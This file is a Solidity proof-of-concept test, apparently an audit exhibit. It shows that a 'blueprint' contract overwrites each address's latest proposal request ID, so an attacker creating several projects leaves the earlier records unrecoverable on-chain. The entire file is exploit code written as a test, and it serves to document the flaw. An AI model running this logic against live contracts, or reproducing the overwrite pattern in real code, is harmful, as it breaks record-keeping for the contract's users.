// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L03_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        uint256 n = 5;
        bytes32[] memory requestIDs = _submitLoop(attacker, n);

        // Only the final requestID survives in latestProposalRequestID[attacker].
        bytes32 latest = blueprint.getLatestProposalRequestID(attacker);
        assertEq(latest, requestIDs[n - 1], "latest should be final requestID");

        // Earlier requestIDs are no longer retrievable: the only public getter
        // returns the final one, so history for projects 0..n-2 is lost.
        for (uint256 i = 0; i < n - 1; i++) {
            assertTrue(latest != requestIDs[i], "earlier requestID should be lost");
        }

        // Prove the earlier records are truly inaccessible: getProjectInfo has
        // hasProjectNew and therefore reverts for any existing project, so there
        // is no on-chain getter exposing the overwritten proposal request IDs.
        bytes32 pid0 = keccak256(abi.encodePacked("proj", uint256(0)));
        (bool ok,) = address(blueprint).staticcall(
            abi.encodeWithSignature("getProjectInfo(bytes32)", pid0)
        );
        assertFalse(ok, "getProjectInfo should revert for existing project");

        _impact("broken_invariant", 1);
        _impact("records_lost", n - 1);
    }

    function _submitLoop(address attacker, uint256 n) private returns (bytes32[] memory requestIDs) {
        requestIDs = new bytes32[](n);
        vm.startPrank(attacker);
        for (uint256 i = 0; i < n; i++) {
            bytes32 pid = keccak256(abi.encodePacked("proj", i));
            string memory recParam = string(abi.encodePacked("r", i));
            requestIDs[i] = blueprint.createProjectIDAndProposalRequest(pid, recParam, "https://x");
        }
        vm.stopPrank();
    }
}
